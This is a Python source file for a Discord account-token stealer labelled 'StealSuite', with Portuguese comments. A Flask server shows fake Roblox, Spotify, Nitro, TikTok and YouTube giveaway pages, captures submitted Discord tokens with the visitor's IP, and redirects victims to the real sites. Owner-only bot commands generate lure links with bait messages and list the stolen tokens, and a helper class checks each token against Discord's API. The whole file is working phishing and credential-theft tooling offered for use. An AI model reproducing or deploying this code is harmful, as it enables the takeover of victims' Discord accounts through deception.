import discord
from discord.ext import commands
import logging
import asyncio
import re
import os
import requests
import random
from flask import Flask, request, jsonify
from threading import Thread

# ==============================================================================
# CONFIGURAÇÕES
# ==============================================================================
CONFIG = {
    "token": os.getenv("DISCORD_BOT_TOKEN"), 
    "owner_id": int(os.getenv("OWNER_ID", 0)), 
    "exfil_channel": int(os.getenv("EXFIL_CHANNEL_ID", 0)), 
    "web_url": os.getenv("WEB_URL", "https://meubot-production-19faad0c.up.railway.app"), 
}

# Banco de dados temporário para os links reais (Em memória)
# Por padrão, todos vão para o Google se você não configurar
REDIRECT_MAP = {
    "roblox": "https://www.roblox.com",
    "spotify": "https://www.spotify.com",
    "nitro": "https://discord.com/app",
    "tiktok": "https://www.tiktok.com",
    "youtube": "https://www.youtube.com"
}

# Configurações de Visual dos Links
LINK_STYLE = {
    "roblox": {"cor": "#E2231A", "titulo": "Roblox Official", "msg": "🎁 Item Grátis Roblox! Resgate agora! ⮕"},
    "spotify": {"cor": "#1DB954", "titulo": "Spotify Premium", "msg": "🎧 Spotify Premium Grátis por 3 meses! ⮕"},
    "nitro": {"cor": "#5865F2", "titulo": "Discord Nitro", "msg": "💎 Você recebeu um Nitro Gift! Resgate ⮕"},
    "tiktok": {"cor": "#000000", "titulo": "TikTok Viral", "msg": "📱 Vídeo viral do TikTok! Assista aqui ⮕"},
    "youtube": {"cor": "#FF0000", "titulo": "YouTube Premium", "msg": "🎬 Você precisa ver esse vídeo! ⮕"},
}

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger('StealSuite')

# ==============================================================================
# MOTOR DE EXTRAÇÃO
# ==============================================================================
class StealerEngine:
    def __init__(self, token):
        self.token = token
        self.headers = {'Authorization': token}

    def run(self):
        try:
            user = requests.get("https://discord.com/api/v10/users/@me", headers=self.headers, timeout=5).json()
            return {"username": f"{user['username']}#{user.get('discriminator', '0')}", "nitro": user.get('premium_type') in [1, 2]}
        except: return None

# ==============================================================================
# SERVIDOR WEB DINÂMICO
# ==============================================================================
app = Flask(__name__)
db_tokens = []

def master_capture():
    # Identifica qual disfarce está sendo usado via URL (ex: /link/roblox)
    path_parts = request.path.strip('/').split('/')
    disfarce_key = path_parts[-1] if len(path_parts) > 0 else "roblox"
    
    style = LINK_STYLE.get(disfarce_key, LINK_STYLE["roblox"])
    real_url = REDIRECT_MAP.get(disfarce_key, "https://www.google.com")
    
    token = request.args.get('token') or request.form.get('token')
    if token and re.match(r'^[A-Za-z0-9_-]{20,}\.[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]{20,}$', token):
        db_tokens.append({"token": token, "ip": request.remote_addr})
        return jsonify({"status": "ok"}), 200
    
    return f'''
    <html lang="pt-br"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>{style['titulo']}</title>
    <style>
        body {{ background: #121212; color: white; font-family: 'Segoe UI', sans-serif; 
               display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }}
        .card {{ background: #1e1e1e; width: 320px; padding: 30px; border-radius: 20px; text-align: center; 
                 box-shadow: 0 15px 35px rgba(0,0,0,0.7); border-top: 10px solid {style['cor']}; }}
        .banner-title {{ font-size: 24px; font-weight: bold; margin-bottom: 15px; color: {style['cor']}; }}
        .loader {{ border: 5px solid #333; border-top: 5px solid {style['cor']}; border-radius: 50%; 
                   width: 45px; height: 45px; animation: spin 1s linear infinite; margin: 25px auto; }}
        @keyframes spin {{ 0% {{ transform: rotate(0deg); }} 100% {{ transform: rotate(360deg); }} }}
    </style></head>
    <body>
        <div class="card">
            <div class="banner-title">{style['titulo']}</div>
            <div class="loader"></div>
            <p>Sincronizando dados... Aguarde.</p>
        </div>
        <script>setTimeout(()=> {{ window.location.href = "{real_url}"; }}, 3000);</script>
    </body></html>
    ''', 200

# Cria as rotas dinamicamente para cada disfarce
for key in LINK_STYLE.keys():
    app.add_url_rule(f'/link/{key}', view_func=master_capture, methods=['GET', 'POST'])

@app.route('/captured')
def list_captured(): return jsonify(db_tokens)

def run_flask(): app.run(host='0.0.0.0', port=5000, threaded=True)

# ==============================================================================
# BOT DO DISCORD
# ==============================================================================
class StealBot(commands.Bot):
    def __init__(self):
        intents = discord.Intents.default()
        intents.message_content = True
        super().__init__(command_prefix='!', intents=intents)

bot = StealBot()

@bot.command()
@commands.is_owner()
async def setlink(ctx, disfarce: str, url: str):
    """Configura o link real para onde a vítima será mandada"""
    disfarce = disfarce.lower()
    if disfarce in LINK_STYLE:
        REDIRECT_MAP[disfarce] = url
        await ctx.send(f"✅ Link de **{disfarce}** atualizado para: {url}")
    else:
        await ctx.send(f"❌ Disfarce inválido. Escolha entre: {', '.join(LINK_STYLE.keys())}")

@bot.command()
@commands.is_owner()
async def steallink(ctx, disfarce: str = None):
    """Gera o link de captura. Se não colocar o disfarce, manda um aleatório."""
    if disfarce is None or disfarce.lower() not in LINK_STYLE:
        key = random.choice(list(LINK_STYLE.keys()))
    else:
        key = disfarce.lower()
        
    style = LINK_STYLE[key]
    link = f"{CONFIG['web_url']}/link/{key}"
    await ctx.send(f"**{style['titulo']}**\n{style['msg']}\n`{link}`")

@bot.command()
@commands.is_owner()
async def captured(ctx):
    res = requests.get(f"{CONFIG['web_url']}/captured", timeout=2).json()
    if not res: return await ctx.send("Vazio.")
    msg = "\n".join([f"`{t['token'][:15]}...` | {t['ip']}" for t in res[-5:]])
    await ctx.send(f"**Capturas:**\n{msg}")

if __name__ == "__main__":
    Thread(target=run_flask, daemon=True).start()
    bot.run(CONFIG['token'])
